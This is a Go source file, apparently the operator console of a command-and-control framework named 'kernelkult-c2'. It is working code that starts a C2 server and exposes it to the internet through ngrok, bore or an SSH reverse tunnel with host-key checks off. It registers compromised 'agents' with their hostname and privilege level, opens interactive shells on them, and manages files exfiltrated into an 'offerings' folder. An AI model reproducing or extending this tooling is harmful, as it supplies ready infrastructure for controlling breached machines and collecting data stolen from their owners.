package cli

import (
	"bufio"
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/ash7x/kernelkult-c2/internal/agent"
	"github.com/ash7x/kernelkult-c2/internal/server"
)

type TunnelConfig struct {
	Enabled   bool
	Type      string // "serveo", "ngrok", "off"
	Value     string // subdomain or auth token
	PublicURL string // Extracted HTTPS URL
}

type C2Mode struct {
	console       *Console
	port          int
	tunnel        TunnelConfig
	httpSrv       *http.Server
	tunnelCmd     *exec.Cmd
	logFile       *os.File
	mu            sync.Mutex
	db            *agent.DB
	operatorToken string // Fix #1: KK-Operator-Token parsed from log or generated
}

func NewC2Mode(c *Console) *C2Mode {
	return &C2Mode{
		console: c,
		port:    5000,
		tunnel:  TunnelConfig{Enabled: false, Type: "off"},
	}
}

// adminPost sends an authenticated POST request to a local admin endpoint.
// Fix #1: Injects KK-Operator-Token header for all operator-facing calls.
func (m *C2Mode) adminPost(url string, payload interface{}) error {
	body, _ := json.Marshal(payload)
	req, err := http.NewRequest("POST", url, bytes.NewBuffer(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("KK-Operator-Token", m.operatorToken)
	client := &http.Client{Timeout: 5 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	resp.Body.Close()
	return nil
}

// adminGet sends an authenticated GET request to a local admin endpoint.
func (m *C2Mode) adminGet(url string) (*http.Response, error) {
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("KK-Operator-Token", m.operatorToken)
	client := &http.Client{Timeout: 5 * time.Second}
	return client.Do(req)
}

func (m *C2Mode) HandleCommand(line string) {
	parts := strings.Fields(line)
	if len(parts) == 0 {
		return
	}
	cmd := parts[0]

	switch {
	case line == "help" || line == "?":
		m.printHelp()
	case strings.HasPrefix(line, "set tunnel"):
		m.handleSetTunnel(parts)
	case strings.HasPrefix(line, "start c2"):
		m.handleStart(parts)
	case line == "stop c2":
		m.handleStop()
	case line == "status c2":
		m.handleStatus()
	case line == "tunnel status":
		m.handleTunnelStatus()
	case line == "logs c2":
		m.handleLogs()
	case line == "info":
		m.handleInfo()
	case line == "check agents":
		m.checkAgents()
	case cmd == "remove" && len(parts) >= 3 && parts[1] == "agent":
		if parts[2] == "all" {
			m.handleRemoveAllAgents()
		} else {
			m.handleRemoveAgent(parts[2])
		}
	case cmd == "use" && len(parts) >= 3 && parts[1] == "agent":
		m.useAgent(parts[2])
	case cmd == "back":
		fmt.Println("[*] Returning to main mode.")
		m.console.setMode(ModeMain)
	default:
		fmt.Printf("[-] Unknown C2 command: %s\n", line)
	}
}

func (m *C2Mode) printHelp() {
	fmt.Println(`
  COMMAND                            DESCRIPTION
  -------                            -----------
  set tunnel ssh                     Enable Pinggy.io SSH tunnel (reliable)
  set tunnel bore [port]             Enable bore tunnel (bore.pub) [optional port]
  set tunnel ngrok <auth_token>      Enable ngrok tunnel with authtoken
  set tunnel off                     Disable tunneling
  start c2 [--port N]                Start C2 server on port N (default 5000) inside background process
  stop c2                            Stop the C2 server and tunnel
  status c2                          Show C2 server status and PID
  tunnel status                      Show active tunnel details
  logs c2                            Tail server logs in real-time (Ctrl+C to quit)
  info                               Show current C2 configuration (port, tunnel)
  check agents                       List registered agents
  remove agent <id>                  Delete an agent and its data from the C2
  remove agent all                   Delete ALL agents and all C2 data
  use agent <id>                     Enter interactive mode for an agent
  back                               Return to main mode
  help                               Show this help message`)
}

func (m *C2Mode) handleSetTunnel(parts []string) {
	if len(parts) < 3 {
		fmt.Println("[-] Usage: set tunnel <serveo|ngrok|off> [value]")
		return
	}
	ttype := parts[2]

	m.mu.Lock()
	// 1. Check if server is running before even trying to set tunnel
	if ttype != "off" && m.httpSrv == nil {
		m.mu.Unlock()
		fmt.Println("[-] C2 server is not running. Start it first with 'start c2'")
		return
	}

	// 2. Clear previous tunnel if active
	if m.tunnel.Enabled {
		m.mu.Unlock()
		fmt.Println("[*] Stopping existing tunnel...")
		m.stopTunnelUnsafe()
		m.mu.Lock()
	}

	switch ttype {
	case "off":
		m.tunnel.Enabled = false
		m.tunnel.Type = "off"
		m.tunnel.PublicURL = ""
		m.mu.Unlock()
		fmt.Println("[+] Tunnel disabled.")
		return

	case "ssh":
		m.tunnel.Enabled = true
		m.tunnel.Type = "ssh"
		m.tunnel.Value = ""

	case "bore":
		m.tunnel.Enabled = true
		m.tunnel.Type = "bore"
		if len(parts) >= 4 {
			m.tunnel.Value = parts[3] // The requested port
		} else {
			m.tunnel.Value = ""
		}

	case "ngrok":
		m.tunnel.Enabled = true
		m.tunnel.Type = "ngrok"
		if len(parts) >= 4 {
			m.tunnel.Value = strings.Join(parts[3:], " ")
		} else {
			m.tunnel.Value = ""
		}

	default:
		m.mu.Unlock()
		fmt.Printf("[-] Unknown tunnel type: %s\n", ttype)
		return
	}
	m.mu.Unlock()

	// 3. Start the newly configured tunnel (mutex is now free)
	if ttype == "bore" {
		if !m.checkBoreBinary() {
			return
		}
	}

	if err := m.startTunnelUnsafe(); err != nil {
		fmt.Printf("[-] Failed to start tunnel: %v\n", err)
	}
}

func (m *C2Mode) checkBoreBinary() bool {
	// 1. Check local bin/bore
	localPath := "./bin/bore"
	if _, err := os.Stat(localPath); err == nil {
		return true
	}

	// 2. Check PATH
	_, err := exec.LookPath("bore")
	if err == nil {
		return true
	}

	fmt.Println("[!] Bore binary not found. Please install it first:")
	fmt.Println("    curl -L https://github.com/ekzhang/bore/releases/download/v0.5.0/bore-v0.5.0-x86_64-unknown-linux-musl.tar.gz | tar xz")
	return false
}

func (m *C2Mode) handleTunnelStatus() {
	m.mu.Lock()
	defer m.mu.Unlock()

	if !m.tunnel.Enabled || m.tunnelCmd == nil || m.tunnelCmd.Process == nil {
		fmt.Println("[-] Tunnel is not active.")
		return
	}

	if err := m.tunnelCmd.Process.Signal(syscall.Signal(0)); err == nil {
		if m.tunnel.PublicURL != "" {
			fmt.Printf("[+] Tunnel active: %s (PID %d)\n", m.tunnel.PublicURL, m.tunnelCmd.Process.Pid)
		} else {
			fmt.Printf("[+] Tunnel running (PID %d), but URL hasn't been captured yet.\n", m.tunnelCmd.Process.Pid)
		}
	} else {
		fmt.Println("[-] Tunnel process died unexpectedly.")
	}
}

func (m *C2Mode) handleStart(args []string) {
	m.mu.Lock()
	if m.httpSrv != nil {
		m.mu.Unlock()
		fmt.Println("[-] C2 server is already running.")
		return
	}
	m.mu.Unlock()

	// 1. Parse port
	port := 5000
	for i, p := range args {
		if p == "--port" && i+1 < len(args) {
			pVal, err := strconv.Atoi(args[i+1])
			if err == nil {
				port = pVal
			}
		}
	}

	if m.isPortBusy(port) {
		fmt.Printf("[-] Port %d is already in use.\n", port)
		return
	}

	// 2. Setup Logging
	logFile, err := os.OpenFile("c2.log", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0666)
	if err != nil {
		fmt.Printf("[!] Could not open c2.log: %v\n", err)
		return
	}
	m.logFile = logFile

	// Fix #40: Redirect global logger to c2.log to avoid console noise
	log.SetOutput(logFile)

	// 3. Initialize Tokens and Keys
	agentToken := loadOrCreateToken("KK_AGENT_TOKEN")
	operatorToken := loadOrCreateToken("KK_OPERATOR_TOKEN")
	m.operatorToken = operatorToken
	m.console.buildCfg.AgentToken = agentToken // Task #17: Auto-sync token to build mode

	masterKey := loadOrCreateMasterKey(m.console.projectRoot)

	// 4. Initialize Database
	dbPath := filepath.Join(m.console.projectRoot, "kernelkult.db")
	db, err := agent.InitDB(dbPath, masterKey)
	if err != nil {
		fmt.Printf("[!] Database initialization failed: %v\n", err)
		logFile.Close()
		return
	}
	m.db = db

	// 5. Start Server Goroutine
	srvLogger := log.New(logFile, "[SRV] ", log.LstdFlags)
	srv := server.NewServer(db, agentToken, operatorToken, srvLogger)
	addr := fmt.Sprintf("0.0.0.0:%d", port)

	m.httpSrv = &http.Server{
		Addr:    addr,
		Handler: srv.Router,
	}

	fmt.Fprintf(logFile, "\n--- Session Started: %s ---\n", time.Now().Format(time.RFC3339))
	fmt.Fprintf(logFile, "[+] Agent Token    (KK_AGENT_TOKEN):    %s\n", agentToken)
	fmt.Fprintf(logFile, "[+] Operator Token (KK_OPERATOR_TOKEN): %s\n", operatorToken)
	fmt.Fprintf(logFile, "[*] C2 API Server running on %s\n", addr)

	go func() {
		if err := m.httpSrv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			fmt.Printf("\n[!] C2 Server Error: %v\n", err)
		}
	}()

	m.port = port
	m.console.c2Port = port

	fmt.Printf("[*] C2 process initialized in-process on port %d.\n", port)
	fmt.Printf("[+] Agent Token: %s...\n", agentToken[:8])
	fmt.Println("[*] Logs being written to c2.log")

	// Start health worker (Task #29: Faster pruning for Lab Mode)
	go func() {
		ticker := time.NewTicker(60 * time.Second)
		defer ticker.Stop()
		for range ticker.C {
			m.mu.Lock()
			if m.db == nil {
				m.mu.Unlock()
				return
			}
			pruned, _ := m.db.PruneStaleAgents(2 * time.Minute)
			if pruned > 0 {
				log.Printf("[*] Pruned %d stale agents (2m timeout)", pruned)
			}
			m.mu.Unlock()
		}
	}()

	if m.tunnel.Enabled {
		go func() {
			if err := m.startTunnelUnsafe(); err != nil {
				fmt.Printf("\n[-] Background tunnel failed: %v\nKernel@c2 ~ ", err)
			}
		}()
	}
}

// loadOrCreateToken helper (moved from main.go logic)
func loadOrCreateToken(envKey string) string {
	if val := os.Getenv(envKey); val != "" {
		return val
	}
	b := make([]byte, 32)
	rand.Read(b)
	return hex.EncodeToString(b)
}

// loadOrCreateMasterKey helper (moved from main.go logic)
func loadOrCreateMasterKey(root string) []byte {
	keyPath := filepath.Join(root, "keys", "master.key")
	os.MkdirAll(filepath.Join(root, "keys"), 0700)
	if data, err := os.ReadFile(keyPath); err == nil && len(data) == 32 {
		return data
	}
	key := make([]byte, 32)
	rand.Read(key)
	os.WriteFile(keyPath, key, 0600)
	return key
}

func (m *C2Mode) isPortBusy(port int) bool {
	ln, err := net.Listen("tcp", fmt.Sprintf("0.0.0.0:%d", port))
	if err != nil {
		return true
	}
	ln.Close()
	return false
}

func (m *C2Mode) startTunnelUnsafe() error {
	m.mu.Lock()
	if m.tunnelCmd != nil && m.tunnelCmd.Process != nil {
		m.mu.Unlock()
		return errors.New("tunnel already running")
	}
	ttype := m.tunnel.Type
	value := m.tunnel.Value
	port := m.port
	logFile := m.logFile
	m.mu.Unlock()

	fmt.Printf("[*] Starting %s tunnel...\n", ttype)

	var cmd *exec.Cmd
	switch ttype {
	case "ssh":
		// ssh -p 443 -R 80:localhost:PORT a.pinggy.io
		// Use -o BatchMode=yes to avoid interactive prompts
		cmd = exec.Command("ssh", "-p", "443", "-R", "80:localhost:"+strconv.Itoa(port), "a.pinggy.io", "-o", "StrictHostKeyChecking=no", "-o", "BatchMode=yes")
	case "bore":
		// bore local <port> --to bore.pub [--port <remote_port>]
		// Use RUST_LOG=info to ensure we see the "remote forwarding at" line
		exePath := "./bin/bore"
		if _, err := os.Stat(exePath); os.IsNotExist(err) {
			exePath = "bore" // fallback to PATH
		}
		args := []string{"local", strconv.Itoa(port), "--to", "bore.pub"}
		if value != "" {
			args = append(args, "--port", value)
		}
		cmd = exec.Command(exePath, args...)
		cmd.Env = append(os.Environ(), "RUST_LOG=info")

	case "ngrok":
		// Find ngrok binary: check ./bin/ngrok, ~/bin/ngrok, then PATH
		ngrokPath := "./bin/ngrok"
		if _, err := os.Stat(ngrokPath); os.IsNotExist(err) {
			homeDir, _ := os.UserHomeDir()
			ngrokPath = filepath.Join(homeDir, "bin", "ngrok")
			if _, err := os.Stat(ngrokPath); os.IsNotExist(err) {
				ngrokPath = "ngrok" // fallback to PATH
			}
		}
		args := []string{"http", strconv.Itoa(port), "--log=stdout"}
		if value != "" {
			args = append(args, "--authtoken", value)
		}
		cmd = exec.Command(ngrokPath, args...)

	default:
		return fmt.Errorf("unknown tunnel type: %s", ttype)
	}

	// Capture stdout and stderr
	stdoutPipe, err := cmd.StdoutPipe()
	if err != nil {
		return err
	}
	stderrPipe, err := cmd.StderrPipe()
	if err != nil {
		return err
	}

	if err := cmd.Start(); err != nil {
		return fmt.Errorf("failed to start tunnel cmd: %v", err)
	}

	m.mu.Lock()
	m.tunnelCmd = cmd
	m.tunnel.PublicURL = ""
	m.mu.Unlock()

	// Parse outputs in background
	urlChan := make(chan string, 10)
	errChan := make(chan string, 1)
	ansiRegex := regexp.MustCompile(`\x1b\[[0-9;]*m`)
	boreRegex := regexp.MustCompile(`(?i)(?:listening at|remote forwarding at)[^0-9a-zA-Z]*([a-zA-Z0-9.-]+:[0-9]+)`)
	pinggyRegex := regexp.MustCompile(`https?://[a-zA-Z0-9.-]+\.pinggy\.(link|mobi|io)`)
	ngrokRegex := regexp.MustCompile(`url=(https://[a-zA-Z0-9-]+\.ngrok\.io|https://[a-zA-Z0-9-]+\.ngrok-free\.app)`)

	scanPipe := func(pipe io.ReadCloser, isError bool) {
		scanner := bufio.NewScanner(pipe)
		for scanner.Scan() {
			line := scanner.Text()
			if line == "" {
				continue
			}

			cleanLine := ansiRegex.ReplaceAllString(line, "")
			prefix := "[Tunnel]"
			if isError {
				prefix = "[Tunnel ERR]"
			}

			if logFile != nil {
				logFile.WriteString(fmt.Sprintf("%s %s\n", prefix, cleanLine))
				logFile.Sync()
			}

			if ttype == "bore" {
				if match := boreRegex.FindStringSubmatch(cleanLine); len(match) > 1 {
					url := match[1]
					if !strings.HasPrefix(url, "http") {
						url = "http://" + url
					}
					select {
					case urlChan <- url:
					default:
					}
				} else if strings.Contains(cleanLine, "is not available") || strings.Contains(cleanLine, "Permission denied") {
					select {
					case errChan <- cleanLine:
					default:
					}
				}
			} else if ttype == "ssh" {
				// Pinggy pattern: http://[...].a.pinggy.link
				if url := pinggyRegex.FindString(cleanLine); url != "" {
					if !strings.Contains(url, "dashboard.pinggy") {
						select {
						case urlChan <- url:
						default:
						}
					}
				}
				if strings.Contains(cleanLine, "Permission denied") || strings.Contains(cleanLine, "Host key verification failed") {
					select {
					case errChan <- cleanLine:
					default:
					}
				}
			} else if ttype == "ngrok" {
				if match := ngrokRegex.FindStringSubmatch(cleanLine); len(match) > 1 {
					select {
					case urlChan <- match[1]:
					default:
					}
				}
			}
		}
	}

	go scanPipe(stdoutPipe, false)
	go scanPipe(stderrPipe, true)

	// Wait up to 30 seconds for the URL or Error
	select {
	case foundURL := <-urlChan:
		m.mu.Lock()
		m.tunnel.PublicURL = foundURL
		m.mu.Unlock()
		fmt.Printf("[+] Tunnel established.\n[+] Public URL: %s\n", foundURL)
	case errMsg := <-errChan:
		fmt.Printf("[-] Tunnel error: %s\n", errMsg)
		m.stopTunnelUnsafe()
	case <-time.After(30 * time.Second):
		fmt.Println("[-] Tunnel started, but didn't receive a public URL in 30s. Check 'logs c2' or 'tunnel status' later.")
	}

	return nil
}

func (m *C2Mode) stopTunnelUnsafe() {
	m.mu.Lock()
	defer m.mu.Unlock()

	if m.tunnelCmd != nil && m.tunnelCmd.Process != nil {
		m.tunnelCmd.Process.Kill()
		m.tunnelCmd.Wait()
		m.tunnelCmd = nil
		m.tunnel.PublicURL = ""
		fmt.Println("[+] Tunnel process stopped.")
	}
}

func (m *C2Mode) handleStop() {
	m.mu.Lock()
	active := (m.httpSrv != nil) || (m.tunnelCmd != nil)
	m.mu.Unlock()

	if !active {
		fmt.Println("[-] C2 server is not running.")
		return
	}
	m.StopAll()
}

func (m *C2Mode) StopAll() {
	m.stopTunnelUnsafe()

	m.mu.Lock()
	defer m.mu.Unlock()

	if m.httpSrv != nil {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		m.httpSrv.Shutdown(ctx)
		m.httpSrv = nil

		if m.logFile != nil {
			m.logFile.Close()
			m.logFile = nil
			// Fix #41: Reset logger to stderr when server is stopped
			log.SetOutput(os.Stderr)
		}
		if m.db != nil {
			m.db.Close()
			m.db = nil
		}
		fmt.Println("[+] C2 server stopped.")
	}
}

func (m *C2Mode) handleStatus() {
	m.mu.Lock()
	defer m.mu.Unlock()

	fmt.Println("\n  Server Status:")
	fmt.Println("  --------------")
	if m.httpSrv != nil {
		fmt.Printf("  C2 Server : RUNNING (In-Process) on port %d\n", m.port)
	} else {
		fmt.Println("  C2 Server : STOPPED")
	}

	if m.tunnelCmd != nil && m.tunnelCmd.Process != nil {
		if err := m.tunnelCmd.Process.Signal(syscall.Signal(0)); err == nil {
			fmt.Printf("  Tunnel    : RUNNING (PID %d) - Type: %s\n", m.tunnelCmd.Process.Pid, m.tunnel.Type)
		} else {
			fmt.Println("  Tunnel    : DEAD")
		}
	} else {
		fmt.Println("  Tunnel    : STOPPED / NO TUNNEL")
	}
	fmt.Println()
}

func (m *C2Mode) handleLogs() {
	if _, err := os.Stat("c2.log"); os.IsNotExist(err) {
		fmt.Println("[-] c2.log does not exist yet.")
		return
	}

	fmt.Println("[*] Tailing c2.log (Press Ctrl+C to return to prompt)...")

	cmd := exec.Command("tail", "-f", "c2.log")
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	cmd.Stdin = os.Stdin

	// We start the command and manually wait so interrupt signals (from readline context) propagate cleanly
	if err := cmd.Start(); err != nil {
		fmt.Printf("[-] Failed to tail: %v\n", err)
		return
	}

	cmd.Wait()
	fmt.Println("\n[*] Stopped log tailing.")
}

func (m *C2Mode) handleInfo() {
	m.mu.Lock()
	defer m.mu.Unlock()

	fmt.Println("\n  C2 Configuration:")
	fmt.Println("  -----------------")
	fmt.Printf("  Port         : %d\n", m.port)
	fmt.Printf("  Tunnel State : %v\n", m.tunnel.Enabled)
	if m.tunnel.Enabled {
		fmt.Printf("  Tunnel Type  : %s\n", m.tunnel.Type)
		fmt.Printf("  Tunnel Value : %s\n", m.tunnel.Value)
	}
	fmt.Println()
}

func (m *C2Mode) checkAgents() {
	m.mu.Lock()
	db := m.db
	m.mu.Unlock()

	if db == nil {
		fmt.Println("[-] C2 server is not running or DB not accessible. Use 'start c2' first.")
		return
	}

	agents, err := db.ListAgents()
	if err != nil {
		fmt.Printf("[!] Error listing agents: %v\n", err)
		return
	}
	if len(agents) == 0 {
		fmt.Println("[-] No agents registered.")
		return
	}

	fmt.Printf("\n  %-20s %-10s %-12s %-8s %-10s %s\n", "ID", "OS", "HOSTNAME", "PRIV", "STATUS", "LAST SEEN")
	fmt.Printf("  %-20s %-10s %-12s %-8s %-10s %s\n", "----", "----", "--------", "----", "------", "---------")
	for _, a := range agents {
		fmt.Printf("  %-20s %-10s %-12s %-8s %-10s %s\n",
			a.ID, a.OS, a.Hostname, a.Integrity, a.Status,
			a.LastSeen.Local().Format("2006-01-02 15:04:05"))
	}
	fmt.Println()
}

func (m *C2Mode) useAgent(agentID string) {
	m.mu.Lock()
	db := m.db
	m.mu.Unlock()

	if db == nil {
		fmt.Println("[-] C2 server is not running. Use 'start c2' first.")
		return
	}
	a, err := db.GetAgent(agentID)
	if err != nil {
		fmt.Printf("[-] Agent not found: %s\n", agentID)
		return
	}

	m.console.activeAgent = a.ID
	m.console.waiting = true // Task #22: Start spinner immediately
	fmt.Printf("[*] Entering interactive mode for agent %s (%s / %s).\n", a.ID, a.OS, a.Hostname)

	// 1. Clear any pending shell commands and queue a fresh one
	m.db.ClearPendingCommandsOfType(a.ID, "shell")
	db.QueueCommand(a.ID, "shell", "")

	// 2. Notify background server to prepare shell buffers (Fix #1: use authenticated adminPost)
	c2URL := fmt.Sprintf("http://127.0.0.1:%d/admin/shell/start", m.port)
	if err := m.adminPost(c2URL, map[string]string{"agent_id": a.ID}); err != nil {
		fmt.Printf("[!] Shell init warning: %v\n", err)
	}

	m.console.setMode(ModeAgent)
}

func (m *C2Mode) handleRemoveAgent(agentID string) {
	m.mu.Lock()
	db := m.db
	m.mu.Unlock()

	if db == nil {
		fmt.Println("[-] C2 server is not running. Use 'start c2' first.")
		return
	}

	// Confirm existence before deletion
	_, err := db.GetAgent(agentID)
	if err != nil {
		fmt.Printf("[-] Agent not found: %s\n", agentID)
		return
	}

	// Fix #12: DeleteAgent now returns list of exfil file paths for disk cleanup
	exfilFiles, err := db.DeleteAgent(agentID)
	if err != nil {
		fmt.Printf("[!] Failed to delete agent %s: %v\n", agentID, err)
		return
	}

	// Remove exfil files from disk
	offeringsDir := filepath.Join(m.console.projectRoot, "offerings")
	for _, fp := range exfilFiles {
		fulPath := filepath.Join(offeringsDir, filepath.Base(fp))
		if err := os.Remove(fulPath); err == nil {
			fmt.Printf("[*] Deleted exfil file: %s\n", filepath.Base(fp))
		}
	}
	// Also remove any offerings files prefixed with this agent ID
	if entries, err := os.ReadDir(offeringsDir); err == nil {
		for _, e := range entries {
			if strings.HasPrefix(e.Name(), agentID+"_") {
				os.Remove(filepath.Join(offeringsDir, e.Name()))
				fmt.Printf("[*] Deleted exfil file: %s\n", e.Name())
			}
		}
	}

	fmt.Printf("[+] Agent %s and all associated data purged successfully.\n", agentID)
}

func (m *C2Mode) handleRemoveAllAgents() {
	m.mu.Lock()
	db := m.db
	m.mu.Unlock()

	if db == nil {
		fmt.Println("[-] C2 server is not running. Use 'start c2' first.")
		return
	}

	// Double check with user via readline for consistency
	prompt := "[!] WARNING: This will delete ALL agents and data. Are you sure? (y/n): "
	m.console.rl.SetPrompt(prompt)
	confirm, err := m.console.rl.Readline()

	// Restore C2 prompt
	m.console.rl.SetPrompt("Kernel@c2 ~ ")

	if err != nil || strings.ToLower(strings.TrimSpace(confirm)) != "y" {
		fmt.Println("[*] Operation cancelled.")
		return
	}

	if err := db.DeleteAllAgents(); err != nil {
		fmt.Printf("[!] Failed to delete all agents: %v\n", err)
		return
	}

	fmt.Println("[+] ALL agents and associated data purged successfully.")
}
